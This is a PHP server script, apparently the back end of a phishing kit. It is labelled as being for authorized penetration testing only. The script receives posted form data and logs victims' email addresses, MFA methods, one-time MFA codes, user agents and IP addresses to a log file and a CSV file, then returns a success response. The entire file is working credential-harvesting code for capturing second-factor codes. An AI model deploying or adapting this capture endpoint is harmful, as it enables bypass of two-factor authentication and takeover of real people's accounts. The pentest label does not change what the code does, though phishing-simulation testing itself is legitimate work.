<?php
// MFA Code Capture - For Authorized Penetration Testing Only

header('Content-Type: application/json');

$json = file_get_contents('php://input');
$data = json_decode($json, true);

if ($data) {
    $logEntry = [
        'timestamp' => date('Y-m-d H:i:s'),
        'email' => $data['email'] ?? '',
        'mfaMethod' => $data['mfaMethod'] ?? '',
        'mfaCode' => $data['mfaCode'] ?? '',
        'userAgent' => $_SERVER['HTTP_USER_AGENT'] ?? '',
        'ipAddress' => $_SERVER['REMOTE_ADDR'] ?? '',
        'forwardedFor' => $_SERVER['HTTP_X_FORWARDED_FOR'] ?? ''
    ];
    
    // Log to file
    $logFile = 'captured_mfa.log';
    file_put_contents($logFile, json_encode($logEntry) . "\n", FILE_APPEND | LOCK_EX);
    
    // CSV log
    $csvFile = 'captured_mfa.csv';
    if (!file_exists($csvFile)) {
        file_put_contents($csvFile, "Timestamp,Email,MFA Method,MFA Code,IP Address\n");
    }
    
    $csvLine = sprintf(
        '"%s","%s","%s","%s","%s"' . "\n",
        $logEntry['timestamp'],
        $logEntry['email'],
        $logEntry['mfaMethod'],
        $logEntry['mfaCode'],
        $logEntry['ipAddress']
    );
    file_put_contents($csvFile, $csvLine, FILE_APPEND | LOCK_EX);
    
    echo json_encode(['status' => 'success']);
} else {
    http_response_code(400);
    echo json_encode(['status' => 'error']);
}
?>
